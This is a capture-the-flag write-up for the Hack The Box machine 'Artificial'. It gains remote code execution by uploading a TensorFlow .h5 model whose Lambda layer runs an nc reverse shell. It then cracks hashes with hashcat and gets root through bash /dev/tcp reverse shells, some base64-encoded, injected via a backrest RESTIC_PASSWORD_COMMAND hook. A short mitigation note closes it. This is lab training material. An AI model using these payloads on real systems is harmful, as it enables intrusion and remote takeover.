# Artificial   Htb

> Imported from `/mnt/hgfs/CTF/HTB/Artificial - HTB.pdf`
> Category: `web`

## Page 1

Artificial - HTB


Recon:

 └─$ nmap -sCVT 10.10.11.74
 Starting Nmap 7.95 ( https://nmap.org ) at 2025-06-22 00:31 IST
 Nmap scan report for 10.10.11.74
 Host is up (0.34s latency).
 Not shown: 998 closed tcp ports (conn-refused)
 PORT STATE SERVICE VERSION
 22/tcp open ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
 | ssh-hostkey:
 | 3072 7c:e4:8d:84:c5:de:91:3a:5a:2b:9d:34:ed:d6:99:17 (RSA)
 | 256 83:46:2d:cf:73:6d:28:6f:11:d5:1d:b4:88:20:d6:7c (ECDSA)
 |_ 256 e3:18:2e:3b:40:61:b4:59:87:e8:4a:29:24:0f:6a:fc (ED25519)
 80/tcp open http     nginx 1.18.0 (Ubuntu)
 |_http-server-header: nginx/1.18.0 (Ubuntu)
 |_http-title: Did not follow redirect to http://artificial.htb/
 Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

 Service detection performed. Please report any incorrect results at
 https://nmap.org/submit/ .
 Nmap done: 1 IP address (1 host up) scanned in 61.25 seconds




Enumeration:

## Page 2

Created a demo account to see what is inside




 requirement is




 And one docker file




 To make it work, we can upload exploit.h5 file with the rev shell, we need specific
 version of python 3.10.x and the requirements same as mentioned for tensorflow
 TensorFlow RCE



import tensorflow as tf
import os

def exploit(x):
    import os
    os.system("rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f | /bin/sh -i 2>&1 | nc
10.10.xxxxxx 4444 >/tmp/f")
    return x

## Page 3

model = tf.keras.Sequential()
model.add(tf.keras.layers.Input(shape=(64,)))
model.add(tf.keras.layers.Lambda(exploit))
model.compile()
model.save("exploit.h5")




docker run -it --rm -v "$PWD":/app -w /app tensorflow/tensorflow:2.13.0 python3
exploit.py




 This will create container and run the python script, make sure exploit.py and
 DockerFile are in same folder
 Upload the h5 file on Web UI and click view predictions




python3 -c 'import pty; pty.spawn("/bin/bash")'

## Page 4

hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt




ROOT:

## Page 5

We have config.json in this tar file


cat .config/backrest/config.json
{
  "modno": 2,
  "version": 4,
  "instance": "Artificial",
  "auth": {
    "disabled": false,
    "users": [
      {
        "name": "backrest_root",
        "passwordBcrypt":
"JDJhJDEwJGNWR0l5OVZNWFFkMGdNNWdpbkNtamVpMmtaUi9BQ01Na1Nzc3BiUnV0WVA1OEVCWnovMFFP"
      }
    ]
  }
}

## Page 6

For Flag




For Root Shell


 echo "bash -i >& /dev/tcp/10.10.xx.xx/4444 0>&1" | base64

 # This goes in ENV
 RESTIC_PASSWORD_COMMAND=echo
 "YmFzaCAtaSA+JiAvZGVzxL3RjcC8xMC4xMC4xNi4xMzUvNDQ0NCAwPiYxCg==" | base64 -d | bash

## Page 7

# this added in hooks
 RESTIC_PASSWORD_COMMAND=bash -c ' bash -i >& /dev/tcp/10.10.xx.xxx/4444 0>&1'




   For long term connection




Learning / Mitigations:

## Page 8

The .h5 TensorFlow model upload was parsed/executed without validation, leading to
arbitrary code execution.
Machine Learning file formats (like .h5, .pkl, etc.) can embed malicious code.
